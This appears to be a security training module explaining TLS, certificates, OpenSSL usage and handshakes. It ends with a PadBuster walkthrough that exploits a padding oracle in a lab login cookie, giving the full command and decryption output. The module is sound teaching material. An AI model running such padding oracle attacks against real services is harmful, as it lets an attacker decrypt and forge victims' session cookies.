<!-- htb-academy-module: 184 -->

# Introduction to HTTPS/TLS

The [Hypertext Transfer Protocol (HTTP)](https://www.rfc-editor.org/rfc/rfc2616) is an application-layer protocol used to access resources on the Internet. Since HTTP transmits data in plaintext, it cannot provide confidentiality, integrity, or authenticity of the transmitted data. To overcome these shortcomings of HTTP, the [Hypertext  Transfer Protocol Secure (HTTPS)](https://www.rfc-editor.org/rfc/rfc2818), also called `HTTP over TLS` was created. The [Transport Layer Security (TLS)](https://www.rfc-editor.org/rfc/rfc5246) protocol and its predecessor, the [Secure Sockets Layer (SSL)](https://www.rfc-editor.org/rfc/rfc6101) protocol, are cryptographic protocols that provide secure communication over the Internet by encrypting traffic. TLS protects the confidentiality, integrity, and authenticity of transmitted data. To provide these security services, TLS utilizes a combination of cryptographic algorithms, including symmetric encryption, asymmetric encryption, and Message Authentication Codes (MACs).

Encryption can generally be applied at different levels. These include `encryption-at-rest`, `encryption-in-transit`, and `end-to-end encryption`. `Encryption-at-rest` means that data is stored in an encrypted form to prevent unauthorized access. A typical example is hard drive encryption. When `encryption-in-transit` is applied, data transmitted is encrypted before transmission and decrypted after reception, preventing unauthorized access during transmission. TLS is a form of encryption-in-transit. Lastly, `end-to-end encryption` encrypts data from the actual sender to the final recipient such that no other party can access the data.

To illustrate the difference to encryption-in-transit, consider Alice who wants to send an email to Bob. If they use end-to-end encryption, Alice encrypts the email and sends it to Bob, who decrypts it to access the email. No intermediary servers that the encrypted email is routed over can access it. When TLS and thus encryption-in-transit is used, Alice encrypts the email and sends it to her mail server, which decrypts it and re-encrypts it to forward it to the next server, and so on until the final server sends it to Bob. This protects the email from unauthorized access during transit, but all intermediary servers can access the email in plaintext. However, with end-to-end encryption, only Alice and Bob can access the email.

The primary purpose of this module is to provide insights into web cryptography protocols, their operation, and the vulnerabilities that can arise when using them. Generally speaking, finding vulnerabilities in protocols is rare compared to finding vulnerabilities in specific web applications. That is because protocols such as HTTPS and TLS have been designed with security in mind and revised multiple times to tackle potential security issues. However, if there are security issues in protocols, the impact is generally much higher as well, since a vast number of services are affected. Often, security issues on HTTPS or TLS are not specification flaws but implementation flaws; that is, specific implementations of the protocol do not adhere to the standard correctly or deviate slightly, resulting in security issues.

---

## TLS Overview and Version History

#### What is TLS?

TLS and, before it, SSL are widely used to secure communication on the Internet, including email, file transfer, and web browsing. TLS was developed to address the weaknesses in SSL and has undergone several revisions over the years, each of which has introduced new features and improvements to the protocol. Today, TLS is the standard protocol for secure communication on the Internet.

In the network protocol stack, TLS sits between TCP and the application layer, which can be any application-layer protocol, such as HTTP, SMTP, or FTP. TLS is transparent for the application layer protocol, meaning the application layer protocol does not need to know whether TLS is used. In particular, TLS handles all cryptographic operations; the application layer protocol can operate the same regardless of whether TLS is used or not.

#### Version History

SSL was first developed by Netscape in the mid-1990s as a way to secure communication over the Internet. It quickly became the standard protocol for secure communication and was widely adopted by web browsers and servers. There are three major versions of SSL:

- `SSL 1.0`: This was the initial version of SSL. It was never released to the public due to serious security flaws.
- `SSL 2.0`: This was the first SSL version that became widely used. It was released in 1995. However, it suffered from multiple serious specification flaws that made it impractical to use in some cases and susceptible to cryptographic attacks.
- `SSL 3.0`: This was the last version of SSL. It is a complete redesign of the 2.0 version that fixed the specification flaws. However, from today's perspective, it relies on deprecated cryptographic algorithms and is vulnerable to various attacks.

In response to weaknesses in SSL, the TLS protocol was developed to replace it. TLS was designed to address the vulnerabilities in SSL and to provide stronger encryption and authentication for secure communication. Like SSL, TLS has undergone several revisions, each of which has introduced new features and improvements to the protocol. Some of the key versions of TLS include:

- `TLS 1.0`: This was the first version of TLS and was released in 1999. It was based on SSL 3.0 and included many of the same features as SSL, but with additional security enhancements.
- `TLS 1.1`: This version of TLS was released in 2006 and introduced several important improvements to the protocol, including support for new cryptographic algorithms. Its most important change was replacing the implicit `Initialization Vector (IV)` with an explicit, per-record IV, which addresses CBC attacks such as `BEAST`.
- `TLS 1.2`: This version of TLS was released in 2008 and introduced further security enhancements, including support for stronger cryptographic algorithms and better protection against attacks.
- `TLS 1.3`: This is the latest version of TLS, released in 2018. It includes significant improvements to the protocol, including faster performance and stronger encryption. It enables encryption during the TLS handshake and makes `perfect forward secrecy` mandatory.

In this module, we will discuss attacks that completely broke certain SSL/TLS protocol versions, including SSL 2.0 and SSL 3.0.

#### What is HTTPS?

Now that we have a basic understanding of what TLS is, let's discuss how TLS relates to HTTPS. HTTPS uses TLS in its protocol stack. Thus, HTTPS traffic is encrypted and integrity-protected,  preventing attackers from eavesdropping on or manipulating data. On the application layer, HTTPS is identical to HTTP but with TLS protection. While HTTP uses the protocol scheme `http://` and connects to `TCP-port 80` by default, HTTPS uses `https://` and connects to `TCP-port 443`.

---

## Introduction to TLS Attacks

In this module, we will take a closer look at TLS to gain a broad understanding of how TLS works and what things to look out for when testing TLS configurations. We will discuss common TLS security vulnerabilities to understand what misconfiguration or bugs caused them. Finally, we will discuss how to detect, exploit, and prevent each of these attacks, as well as common misconfigurations related to TLS servers.

#### Padding Oracle Attacks

The first type of TLS attack discussed in this module is the Padding Oracle attack. Padding oracle attacks exploit vulnerable servers that leak information about the correctness of the padding after decrypting a received ciphertext. These attacks can enable an attacker to fully decrypt a ciphertext without knowledge of the encryption key. Examples of Padding Oracle attacks on TLS are the POODLE, DROWN, and Bleichenbacher attacks.

#### Compression Attacks

The second type of TLS attacks discussed in this module are compression attacks. Compression can be applied at the HTTP level or TLS level to increase the performance of data transmission. However, incorrectly configured servers can be exploited, resulting in the leakage of encrypted information such as session cookies or CSRF tokens. Examples of compression-based attacks on TLS are the CRIME and BREACH attacks.

#### Miscellaneous Attacks & Misconfigurations

The last type of TLS attacks discussed in this module are various other attacks that exploit misconfigurations or bugs. A famous example is the Heartbleed bug, which exploits a missing length validation in the OpenSSL library, potentially allowing for a server impersonation via the leakage of private keys. We will also discuss various TLS misconfigurations that can compromise TLS security by utilizing insecure cryptographic primitives.


# Public Key Infrastructure

TLS utilizes both symmetric and asymmetric cryptography. Asymmetric cryptography typically relies on a `public key infrastructure (PKI)`. To fully understand how TLS works, we must first gain a basic understanding of key terms such as PKI, certificates, and certificate authorities.

---

## Public Key Infrastructure

A PKI comprises roles and processes responsible for managing digital certificates, including their distribution, creation, and revocation. Without a proper PKI, public key cryptography would be impractical.

In public key cryptography, the encryption key is different from the decryption key, which is why it is also called `asymmetric` encryption. Each participant owns a key pair consisting of a `public key` used for encryption and a `private key` or `secret key` used for decryption. As its name suggests, the public key is publicly known, allowing anyone to use it to encrypt messages intended for the owner of the corresponding private key. Since messages encrypted with a public key can be decrypted only with the corresponding private key, only the intended recipient can decrypt them. This inherently protects the messages from unauthorized actors. When using digital signatures, messages are signed with the `private key` and verified with the `public key`, enabling anyone to verify that the signature was computed by the owner of the corresponding private key. Here is an overview of commonly used cryptographic algorithms and their type:

| Algorithm | Type       | Purpose                |
| --------- | ---------- | ---------------------- |
| RSA       | asymmetric | Encryption / Signature |
| DSA       | asymmetric | Signature              |
| ECDSA     | asymmetric | Signature              |
| AES       | symmetric  | Encryption             |
| 3DES      | symmetric  | Encryption             |
| ChaCha20  | symmetric  | Encryption             |

However, a conceptual problem arises from acquiring other actors' public keys, as it is impossible to verify their validity. For instance, consider an example where the user `Alice` wants to communicate with `hackthebox.com` privately. To do so, she obtains the public key of `hackthebox.com`, encrypts her message with it, and sends it to the target. Since only `hackthebox.com` knows the corresponding private key for decryption, the message cannot be decrypted by unauthorized actors. But how can Alice be sure that the public key actually belongs to `hackthebox.com` rather than to an attacker who wants to steal Alice's HackTheBox credentials? Assume an attacker intercepts Alice's request to obtain HackTheBox's public key and instead sends Alice his own public key while spoofing the origin to make Alice think it's actually HackTheBox's public key. She would then encrypt her message with the attacker's public key, enabling the attacker to decrypt and access the message. Certificates exist precisely to solve this problem.

![Diagram of encrypted communication between Bob and Alice. Bob encrypts a message using Alice's public key, creating cipher text. Servers transmit the encrypted email. Alice decrypts it with her private key.](images/module-184-004.png)

#### Certificates

The purpose of certificates is to bind a public key to an identity, thereby proving the identity of the public key owner and solving the previously discussed problem.

When accessing a website, we can check the web server's certificate. In Firefox, we can do this by clicking on the lock next to the URL bar, and then `Connection Secure > More Information > View Certificate`.

Let's have a look at the contents of the certificate for `hackthebox.com`:

![Certificate details for hackthebox.com issued by Cloudflare Inc ECC CA-3. Subject: US, California, San Francisco. Validity: Oct 31, 2022 - Oct 31, 2023. Subject Alt Names include DNS names for hackthebox.com.](images/module-184-003.png)

The certificate contains information about the subject. Most importantly, the `Subject Alt Names`, which contain the domain names associated with the public key. Additionally, each certificate has an expiration date and must be renewed before it expires to remain valid.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> Certificates also contain a <code>Common Name (CN)</code> field, which historically held the hostname. It is retained only for compatibility.</p>
    </div>
</div>

If we scroll down a bit, we can see that the certificate also contains the public key:

![Public Key Info: Algorithm is Elliptic Curve, Key Size is 256, Curve is P-256. Public Value is a hexadecimal string.](images/module-184-002.png)

This certificate binds an identity, in this case `HackTheBox`, to the specific public key. But who can issue certificates? And what prevents an attacker from simply creating a certificate with their own public key for the domain `hackthebox.com`, thereby impersonating `HackTheBox` with a forged certificate? That is where `Certificate Authorities` come into play.

#### Certificate Authorities

Certificate authorities (CAs) are entities explicitly authorized to issue certificates. They do this by cryptographically signing a certificate. The identity of the CA is proven by a `CA Certificate`. Just like any other certificate, CA certificates are signed by another CA. This process continues until a `root CA` is reached. The chain from the root CA to the end-user's certificate is referred to as the `certificate chain`. When we look again at `HackTheBox`'s certificate, we can see the certificate chain consisting of three total certificates at the top:

![Certificate details for hackthebox.com issued by Cloudflare Inc ECC CA-3 and Baltimore CyberTrust Root.](images/module-184-001.png)

When accessing a website, the browser validates the whole certificate chain. If any certificate in the chain is invalid or insecure, the browser displays a warning to the user. The `root CA`'s identity is checked against the operating system's or web browser's `trust store`, a curated list of trusted root CAs maintained by vendors.

---

## OpenSSL

[OpenSSL](https://www.openssl.org/) is a project that implements cryptographic algorithms for secure communication. Many Linux distributions rely on OpenSSL, making it essential for encrypted communication on the internet. Security vulnerabilities and bugs in OpenSSL can affect millions of web servers. We can use the OpenSSL client, which is preinstalled on many Linux distributions, to generate our own keys and certificates, convert them to different formats, and perform encryption.

#### Key Generation & Certificate Conversion

We can generate a new RSA key pair with a `2048`-bit length and store it in a file using the following command:

```shell
openssl genrsa -out key.pem 2048

Generating RSA private key, 2048 bit long modulus (2 primes)
..+++++
...............................................................+++++
e is 65537 (0x010001)
```

When we cat the file, it shows us the private key:

```shell
cat key.pem
 
-----BEGIN RSA PRIVATE KEY-----
MIIEowIBAAKCAQEAzCBnKqY7/6joFncQwuMfn9jRJmA4KX3rvAeN9/Zo4ItLWZ6q
<SNIP>
rfrwXh8ZgFAuDx75kxnuzKzzHg+uV2YiS2RMuid03qlW2iKHWUV8
-----END RSA PRIVATE KEY-----
```

We can use openssl to print out the public key as well:

```shell
openssl rsa -in key.pem -pubout

writing RSA key
-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAzCBnKqY7/6joFncQwuMf
n9jRJmA4KX3rvAeN9/Zo4ItLWZ6qnax1RXmAM986GVcTqIlBp7vzzYY3VulcYM/k
78QwQr//nU3zKlPoMOhhhoeuq98tj76dmUYWl9gfyHyg3FIk0yWZuvVSOor5D0Rm
r5PhCu5B7+EpbnbXcfRuyoPJqq78Bs9HOfg0HO++R7Ilpcr6t6WD/ftkr1zEXaWO
cYhYCPdkpouCTsBe8QbRAy6B/E9kbENeRFdTkkX0cM5BSy4MKj9VezygK6kynzE6
KKY1I8pGYChyfWjskbXbaJF9ocBnPAvzM2RzMrw1RhiAT8ErubuMqPYdRQS4RtHV
GQIDAQAB
-----END PUBLIC KEY-----
```

Furthermore, we can download the certificate of any web server:

```shell
openssl s_client -connect hackthebox.com:443 </dev/null 2>/dev/null | openssl x509 > hackthebox.pem
```

This stores the certificate in the `PEM` format. However, there are other formats such as `DER` and `PKCS#7`. We can convert from `PEM` to these formats using openssl:

```shell
# PEM to DER
openssl x509 -outform der -in hackthebox.pem -out hackthebox.der

# PEM to PKCS#7
openssl crl2pkcs7 -nocrl -certfile hackthebox.pem -out hackthebox.p7
```


#### Creating a Self-Signed Certificate

Finally, we can create our own certificate and sign it ourselves. This means that the signature of a CA is not required. We can specify the type of key created, as well as the certificate's algorithm and expiry date. We are also asked to enter a passphrase to protect the private key file and provide subject information for the certificate. We can provide any information we want, including impersonating `HackTheBox` by copying the information from their certificate:

```shell
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out selfsigned.pem -sha256 -days 365 -addext "subjectAltName=DNS:hackthebox.com"

Generating a RSA private key
..++++
.............................................................................................................++++
writing new private key to 'key.pem'
Enter PEM pass phrase:
Verifying - Enter PEM pass phrase:
-----
You are about to be asked to enter information that will be incorporated
into your certificate request.
What you are about to enter is what is called a Distinguished Name or a DN.
There are quite a few fields but you can leave some blank
For some fields there will be a default value,
If you enter '.', the field will be left blank.
-----
Country Name (2 letter code) [AU]:US
State or Province Name (full name) [Some-State]:California
Locality Name (eg, city) []:San Francisco
Organization Name (eg, company) [Internet Widgits Pty Ltd]:Cloudflare, Inc.
Organizational Unit Name (eg, section) []:
Common Name (e.g. server FQDN or YOUR name) []:hackthebox.com
Email Address []:
```

Does this mean we hacked the system and are now able to impersonate HackTheBox? No, because the certificate is self-signed, the web browser does not trust it and displays a warning:

![Security warning from Firefox about a potential risk for 127.0.0.1 due to an invalid, self-signed certificate. Error code: MOZILLA_PKIX_ERROR_SELF_SIGNED_CERT. Options to go back or accept the risk.](images/module-184-005.png)

However, if we were to obtain a CA's private key, we could use it to sign certificates for an arbitrary subject. This would allow us to effectively impersonate anyone. Therefore, the private keys of CAs are among the most protected resources for secure online communication.


#### Performing Encryption

Finally, we can also use openssl to perform encryption. For that, we first create a new key pair and extract the public key to a separate file:

```shell
# create new key pair
openssl genrsa -out rsa.pem 2048

Generating RSA private key, 2048 bit long modulus (2 primes)
..+++++
.............................+++++
e is 65537 (0x010001)


# extract public key
openssl rsa -in rsa.pem -pubout > rsa_pub.pem

writing RSA key
```

We can then use the extracted public key to encrypt a file. Inspecting the encrypted file reveals the binary ciphertext:

```shell
openssl pkeyutl -encrypt -inkey rsa_pub.pem -pubin -pkeyopt rsa_padding_mode:oaep -pkeyopt rsa_oaep_md:sha256 -in msg.txt -out msg.enc

cat msg.enc | xxd | head

00000000: 505a cd92 de93 bc5b 7818 069d 8821 697a  PZ.....[x....!iz
00000010: 37af cd46 99df 81a8 9953 01ed b8a9 3ea2  7..F.....S....>.
00000020: b03a c9e9 3e86 defa 1eed 89b1 fa76 fb4a  .:..>........v.J
00000030: 110e 9b30 8272 bdcf a296 8e9a eed0 3fbe  ...0.r........?.
00000040: 2043 f3e0 63e3 b75b 75c8 43cd 8aaf 547d   C..c..[u.C...T}
00000050: f3d1 1576 9acd f7f7 63b4 6edc 3160 65d1  ...v....c.n.1`e.
00000060: 848f af21 5e3e 664d cf41 3086 939f ed15  ...!^>fM.A0.....
00000070: 39a9 d8fd 20f7 6b49 5f48 57e9 a2b2 e260  9... .kI_HW....`
00000080: e6b0 795c 6207 6a12 5061 94ef 9323 fdc9  ..y\b.j.Pa...#..
00000090: 7306 ae19 c15b 67ce 7ba0 b6ce cadd 6f0b  s....[g.{.....o.
```

Lastly, we can decrypt the encrypted file using the corresponding private key:

```shell
openssl pkeyutl -decrypt -inkey rsa.pem -in msg.enc -pkeyopt rsa_padding_mode:oaep -pkeyopt rsa_oaep_md:sha256 > decrypted.txt

cat decrypted.txt

Hello.World
```


# TLS 1.2 Handshake

The TLS handshake is the process in which the client and server negotiate all the parameters for the TLS session. It always follows a predefined scheme, except for minor deviations that depend on the specific parameters chosen for the connection.

---

## Cipher Suites

In TLS, cipher suites define the cryptographic algorithms used for a connection. That includes the following information:

- The key exchange algorithm
- The method used for authentication
- The encryption algorithm and mode, which provide confidentiality
- The MAC algorithm, which provides integrity protection

As an example, let's have a look at the following TLS 1.2 cipher suite:
`TLS_DH_RSA_WITH_AES_128_CBC_SHA256`

From the name, we can identify the algorithms used by this cipher suite:
- The key exchange algorithm is `Diffie-Hellman (DH)`
- Server authentication is performed via `RSA`
- The encryption algorithm is `AES-128` in `CBC` mode
- The MAC algorithm is a `SHA256` HMAC

All TLS 1.2 cipher suites follow this naming scheme. The encryption algorithm is symmetric due to its significant performance advantages over asymmetric encryption. The encryption key is exchanged using the key exchange algorithm, a type of asymmetric algorithm. The cipher suite used by a specific connection is negotiated in the handshake.

Cipher Suites that use the `TLS_DHE` and `TLS_ECDHE` key exchange algorithms provide `Perfect Forward Secrecy (PFS)`, meaning an attacker is unable to decrypt past messages even after obtaining the server's long-term key in the future. In other words, it protects past communication from potential leaks that may occur in the future. Therefore, PFS cipher suites are preferable if the client supports them. If a non-PFS cipher suite is used and an attacker records an encrypted session, they would be able to decrypt it after stealing the server's long-term key.

---

## Handshake Overview

During the handshake, the client and server establish a connection and negotiate all the required parameters to establish a secure channel for application data. The handshake follows a well-defined schema and varies slightly depending on the negotiated cipher suite.

The handshake begins with the client sending the `ClientHello` message. This message informs the server that the client wants to establish a secure connection. It contains the latest TLS version supported by the client, as well as a list of cipher suites the client supports.

The server responds with a `ServerHello` message. The server chooses a TLS version that is equal to or lower than the version provided by the client. Additionally, the server chooses one of the cipher suites provided in the `ClientHello`.

After agreeing on the TLS version and cryptographic parameters, the server provides a certificate in the `Certificate` message, thereby proving the server's identity to the client.

If a PFS cipher suite was agreed upon, the server then shares fresh key material in the `ServerKeyExchange` message. It contains a key share as well as a signature. This is followed by the `ServerHelloDone` message.

The client responds with the `ClientKeyExchange` message, containing the client's key share. After this, the key exchange is concluded, and both parties share a secret that is used to derive a shared symmetric key. Both parties transmit a `ChangeCipherSpec` message to indicate that all following messages are encrypted using the computed symmetric key. From this point forward, all data is encrypted and MAC-protected.

The final messages in the TLS 1.2 handshake are the `Finished` messages. They prove to both participants that the key exchange and authentication process succeeded and ensure the integrity of the handshake. These messages are already encrypted using the established cryptographic channel.

![Diagram of a 10-step communication process between client and server, including messages like "Client Hello," "Server Hello," "Certificate," "Key Exchange," and "Change Cipher Spec."](images/module-184-006.png)

---

## Analyzing a TLS 1.2 Handshake in Wireshark

Let's examine a TLS 1.2 handshake using [Wireshark](https://www.wireshark.org/), a network protocol analyzer. It can typically be installed from the package manager:
```shell
sudo apt install wireshark
```

We can then start Wireshark with a path to a packet capture (or `pcap`) file to analyze the packets:
```shell
wireshark /path/to/file.pcap
```

After entering the protocol name `tls` in the filter bar, we can see the TLS handshake in Wireshark:

![Network packet capture showing TLSv1.2 protocol communication between 127.0.0.1 addresses. Includes "Client Hello," "Server Hello," "Certificate," "Key Exchange," and "Change Cipher Spec."](images/module-184-010.png)

When expanding the `ClientHello` message, we can inspect the TLS version and supported cipher suites sent by the client:

![Detailed packet capture showing TLSv1.2 handshake protocol "Client Hello." Includes content type, version, random data, session ID, and cipher suites like TLS_RSA_WITH_AES_128_CBC_SHA.](images/module-184-009.png)

Doing the same in the `ServerHello` message reveals the TLS version and cipher suite chosen by the server for this TLS connection:

![Detailed packet capture showing TLSv1.2 handshake protocol "Server Hello." Includes content type, version, random data, session ID, cipher suite TLS_RSA_WITH_3DES_EDE_CBC_SHA, and extensions.](images/module-184-008.png)

Lastly, we can inspect the key information sent by the client in the `ClientKeyExchange` message. In this case, a `TLS_RSA` cipher suite was chosen. Therefore, the key information sent by the client is the shared key encrypted with the server's public key.

![Detailed packet capture showing TLSv1.2 handshake protocol "Client Key Exchange." Includes content type, version, RSA Encrypted PreMaster Secret with encrypted length and value.](images/module-184-007.png)


<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> There is no <code>Server Key Exchange</code> message since the cipher suite does not provide PFS.</p>
    </div>
</div>


# TLS 1.3

TLS 1.3 introduced several improvements over TLS 1.2, including the removal of support for insecure cryptographic parameters, thereby reducing complexity. Furthermore, improvements to the handshake were made to allow for faster session establishment.

---

## Cipher Suites and Cryptography

Several cryptographic improvements have been made in TLS 1.3. These enhancements include removing older, less secure cryptographic techniques and adding newer, more secure ones. TLS 1.3 also includes improved key exchange algorithms. In particular, TLS 1.3 only supports key exchange algorithms that support PFS.

For instance, a TLS 1.3 cipher suite looks like this: `TLS_AES_128_GCM_SHA256`

It is significantly shorter than TLS 1.2 cipher suites, as it only specifies the encryption algorithm and mode, as well as the hash function used for key derivation. TLS 1.3 cipher suites do not specify the server authentication method or the key exchange algorithm.

---

## Handshake

Several changes were introduced in the TLS 1.3 handshake process. Some messages have been redesigned for efficiency, while others have been eliminated completely to reduce handshake latency and overhead, enabling faster connection establishment.

Just like in TLS 1.2, the TLS 1.3 handshake begins with the `ClientHello` message. However, in TLS 1.3, this message includes the client's key share along with the supported cipher suites, eliminating the need for the `ClientKeyExchange` message later in the handshake. This key share is contained in an extension that is sent with the `ClientHello` message.

The server responds with the `ServerHello` message, which confirms the key agreement protocol and specifies the chosen cipher suite, similar to TLS 1.2. This message also contains the server's key share. A fresh key share is always transmitted here to guarantee PFS. This replaces the need for the `ServerKeyExchange` message in TLS 1.2, which was required when PFS cipher suites were used. The server's certificate is transmitted just after the `ServerHello` message and already uses the encrypted channel. After the `Certificate` message, the server sends `CertificateVerify`, a signature over the handshake transcript that proves it holds the private key for the certificate it just presented. This message replaces the signature that TLS 1.2 carried in `ServerKeyExchange`.

The handshake concludes with the `Finished` messages.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0"><b>Note:</b> All messages after the <code>ServerHello</code> are already encrypted. In addition, the TLS 1.3 handshake is significantly shorter than the TLS 1.2 handshake.</p>
    </div>
</div>

![Diagram of a 3-step communication process between client and server. Step 1: Client Hello, supported cipher suites, key agreement protocol, key share. Step 2: Server Hello, key agreement protocol, key share, server finished. Step 3: Client checks certificate, generates keys, client finished.](images/module-184-014.png)

---

## Analyzing a TLS 1.3 Handshake in Wireshark

When looking at a TLS 1.3 handshake in Wireshark, the differences from a TLS 1.2 handshake become apparent. In particular, we can see that there is no `ClientKeyExchange` since it has been removed. The server's `Certificate` message is already encrypted:

![Network packet capture showing TLSv1.3 protocol communication between 127.0.0.1 addresses. Includes "Client Hello," "Server Hello," "Change Cipher Spec," and "Application Data."](images/module-184-013.png)

We can find the client's key share in the `key_share` extension in the `ClientHello` message. In this case, the client selects two different shares for two distinct groups. That is because the group is selected by the server in the `ServerHello` message, which the client has not yet received. Therefore, the client transmits multiple shares to increase the chance of agreement on a group with the server:

![Key share extension details showing type, length, and key share entries. Includes groups x25519 and secp256r1 with key exchange lengths and values.](images/module-184-012.png)


The server's key share can be inspected in the `key_share` extension in the `ServerHello` message. The server chooses a group and only transmits its key share for that group:

![Key share extension details showing type, length, and key share entry. Group x25519 with key exchange length 32 and a key exchange value.](images/module-184-011.png)

From this point on, all transmitted data is encrypted, as indicated by the `EncryptedApplicationData` tag in Wireshark.


# Padding Oracles

Padding Oracle attacks are cryptographic attacks that result from the verbose leakage of information about the decryption process. They are not specific to TLS but can be present in any application that mishandles encryption or decryption.

---

## What is Padding?

To understand Padding Oracle attacks, we first need to examine what padding is and why it is required.

Block ciphers, a type of symmetric encryption algorithm, operate by splitting the input into `blocks` and encrypting the input block by block, hence the name. To do so, the input length must be divisible by the block size. Padding is the data added to the input to achieve the correct length. For instance, AES has a block size of 16 bytes, so if we want to encrypt a 30-byte input, we need to add 2 bytes of padding to make it a multiple of the block size.

When padding is added to the plaintext before encryption, it must be removed from the result of the decryption operation to reconstruct the original plaintext. In particular, the padding needs to be reversible. This sounds intuitive, but might not be trivial. Consider the following example padding:

- We are using a block cipher with a block size of 8 bytes
- Our padding scheme works by appending the byte `FF` until a multiple of the block size is reached

Now consider that we want to encrypt the plaintext byte stream `DE AD BE EF FF`. Since the length of this plaintext is 5 bytes, we need to append 3 bytes of padding such that the plaintext becomes `DE AD BE EF FF FF FF FF`. Now we can encrypt this plaintext using our block cipher and transmit it to the target. After the target received the encrypted message, they decrypt it, resulting in the same plaintext `DE AD BE EF FF FF FF FF`. To reverse the padding, all trailing bytes `FF` are removed, resulting in the plaintext `DE AD BE EF`. However, compared to the original message, this decryption is incorrect. That is because the trailing byte `FF` of the original plaintext is identical to the padding byte. Therefore, it is impossible to determine how many padding bytes must be stripped after decryption. Most padding schemes solve this problem by not simply appending a fixed byte to the end of the plaintext, but encoding the length of the padding as well. That way, the target can compute the padding length after decryption and remove the padding bytes accordingly.

---

## Padding Oracles

Padding Oracle attacks result from the verbose leakage of error messages regarding padding caused by improper implementation or use of cryptographic protocols. As such, padding oracle vulnerabilities are not specific to TLS. Instead, they apply to any situation where padding is mishandled under these circumstances.

More specifically, a padding oracle attack exploits the fact that information about improper padding of a decrypted ciphertext is verbosely leaked, hence the name `padding oracle`. Since the applied padding scheme is generally known in advance, an attacker may be able to forge ciphertexts and brute-force the correct padding byte, which can lead to plaintext leakage. This allows an attacker to decrypt ciphertexts without access to the decryption key. In some cases, an attacker might even be able to encrypt his own plaintext without knowledge of the key.

Decryption in CBC mode works by computing an intermediate result from the current ciphertext block and XORing it with the previous ciphertext block to form the current plaintext block. We assume we are working on the last ciphertext block, so the resulting plaintext contains padding bytes. The attack works by modifying the previous block until a valid padding is reached in the current block, which leaks the intermediate result of the current block. Combining this intermediate result with the knowledge of the unmodified previous block leaks a plaintext byte of the current block. Applying this attack recursively byte-wise leads to the complete decryption of the last plaintext block. The attack can then be applied block-wise to decrypt the complete plaintext without knowledge of the decryption key.

![Diagram of Cipher Block Chaining (CBC) mode decryption. Shows ciphertext blocks being decrypted with a key, using block cipher decryption, and combined with an Initialization Vector (IV) to produce plaintext.](images/module-184-015.png)

We can identify servers vulnerable to padding oracle attacks by observing their behavior when they receive incorrect padding. Any difference in behavior to a correctly padded message can indicate a vulnerability, including verbose error messages, differences in the HTTP status code, variances in the HTTP body, or timing differences.

---

## Tools

Now, let's try to identify and exploit a padding oracle vulnerability in practice. To accomplish this, we will use the tool [PadBuster](https://github.com/AonCyberLabs/PadBuster). It can either be downloaded from the GitHub repository and used with Perl, or installed via the package manager:

```shell
sudo apt install padbuster
```

#### Identification

When we start the exercise at the end of this section, we can see that we have a basic login page:

![Login page with "Crypto Panel - Coming Soon" message. Fields for username and password, and a login button.](images/module-184-018.png)

After logging in with the provided credentials and inspecting the traffic in Burp, we can see that the application sets a custom cookie of the form `user=AAAAAAAAAAAAAAAAAAAAAJQB/nhNEuPuNC8ox7cN1z0=`. The cookie appears to be base64 encoded. However, decoding it reveals only binary data. After attempting to access the admin panel in the application, we get an `Unauthorized` response:

![HTTP request and response details. Request: GET /admin, host 127.0.0.1, user-agent details, and cookie. Response: HTTP/1.0 401 Unauthorized, content type text/html, server details, and date.](images/module-184-017.png)

If we change the `user` cookie in the request to `/admin`, we get a different error message:

![HTTP request and response details. Request: GET /admin, host 127.0.0.1, user-agent details, and invalid cookie. Response: HTTP/1.0 500 Internal Server Error, content type text/html, server details, and "Invalid Padding" message.](images/module-184-016.png)

This error message reveals information about the padding in the ciphertext that is contained in the cookie. Therefore, the web server might be vulnerable to a padding oracle attack.

#### Exploitation

To verify that the server is vulnerable, we will use PadBuster. To display the help, we can type `padbuster` into a terminal:

```shell
padbuster

+-------------------------------------------+
| PadBuster - v0.3.3                        |
| Brian Holyfield - Gotham Digital Science  |
| labs@gdssecurity.com                      |
+-------------------------------------------+
    
    Use: padbuster URL EncryptedSample BlockSize [options]

<SNIP>
```

PadBuster needs the URL, an encrypted sample, and the block size. We obtained an encrypted sample in the `user` cookie, and we can specify the URL to the admin endpoint. We do not know the block size, but we can guess it. We will start with a block size of 16, as this is the standard block size for AES. In practice, we may need to try different block sizes if the attack fails. Typical block sizes are 8 and 16.

Additionally, we need to specify that the ciphertext is contained within a cookie, which we can do with the `-cookies` flag. If the payload was transmitted in a POST parameter, we would have to use the `-post` parameter.

We can also specify the data encoding with the `-encoding` flag. In this case, the data is base64 encoded, which corresponds to the value `0`. This results in the following command:

```shell
padbuster http://<IP>:<PORT>/admin "AAAAAAAAAAAAAAAAAAAAAJQB/nhNEuPuNC8ox7cN1z0=" 16 -encoding 0 -cookies "user=AAAAAAAAAAAAAAAAAAAAAJQB/nhNEuPuNC8ox7cN1z0="

<SNIP>

The following response signatures were returned:

-------------------------------------------------------
ID# Freq    Status  Length  Location
-------------------------------------------------------
1   2   401 12  N/A
2 **    254 500 15  N/A
-------------------------------------------------------

Enter an ID that matches the error condition
NOTE: The ID# marked with ** is recommended : 2

Continuing test with selection 2

[+] Success: (253/256) [Byte 16]
[+] Success: (256/256) [Byte 15]
[+] Success: (137/256) [Byte 14]
[+] Success: (150/256) [Byte 13]
[+] Success: (159/256) [Byte 12]
[+] Success: (142/256) [Byte 11]
[+] Success: (140/256) [Byte 10]
[+] Success: (219/256) [Byte 9]
[+] Success: (149/256) [Byte 8]
[+] Success: (130/256) [Byte 7]
[+] Success: (157/256) [Byte 6]
[+] Success: (207/256) [Byte 5]
[+] Success: (129/256) [Byte 4]
[+] Success: (149/256) [Byte 3]
[+] Success: (132/256) [Byte 2]
[+] Success: (155/256) [Byte 1]

Block 1 Results:
[+] Cipher Text (HEX): 9401fe784d12e3ee342f28c7b70dd73d
[+] Intermediate Bytes (HEX): 757365723d6874622d7374646e740202
[+] Plain Text: user=htb-stdnt

Use of uninitialized value $plainTextBytes in concatenation (.) or string at /usr/bin/padbuster line 361, <STDIN> line 1.
-------------------------------------------------------
** Finished ***

[+] Decrypted value (ASCII): user=htb-stdnt

[+] Decrypted value (HEX): 757365723D6874622D7374646E740202

[+] Decrypted value (Base64): dXNlcj1odGItc3RkbnQCAg==

-------------------------------------------------------
```

